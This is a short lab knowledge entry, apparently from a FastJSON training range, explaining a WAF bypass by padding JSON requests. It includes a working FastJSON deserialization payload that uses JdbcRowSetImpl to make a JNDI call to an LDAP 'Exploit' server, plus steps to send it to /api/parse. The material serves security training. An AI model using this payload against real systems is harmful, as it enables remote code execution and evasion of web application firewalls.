---
id: waf-padding
title: Character Padding Bypass
category: WAF Bypass Techniques
navLabel: Character Padding
navOrder: 28
learnOrder: 52
difficulty: Beginner
affected: Original scenario
scenario: waf-padding
businessEndpoint: /api/parse
businessField: prefs
summary: As with SQL injection, WAFs allow requests with oversized packets. Add a large amount of padding characters to the JSON.
source: 1.0.0
versions: all
---

# Character Padding Bypass

## Overview
As with SQL injection, WAFs allow requests with oversized packets. Add a large amount of padding characters to the JSON.

## Scenario information
- Applicable: all versions
- Method: large packet

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in Expert Mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (Original scenario)
```json
{
  "@type":"com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName":"ldap://127.0.0.1:1389/Exploit",
  "autoCommit":true,
  "padding":"AAAA... (20000 padding characters)"
}
```

## Notes
This entry was fully imported from the 1.0.0 original project scenario "Character Padding Bypass" to keep the knowledge entry complete; detailed chain-level tracking may be expanded in later versions.

## Source
- FastJSON Range 1.0.0 scenario: `waf-padding`
- Default endpoint: `/api/parse`
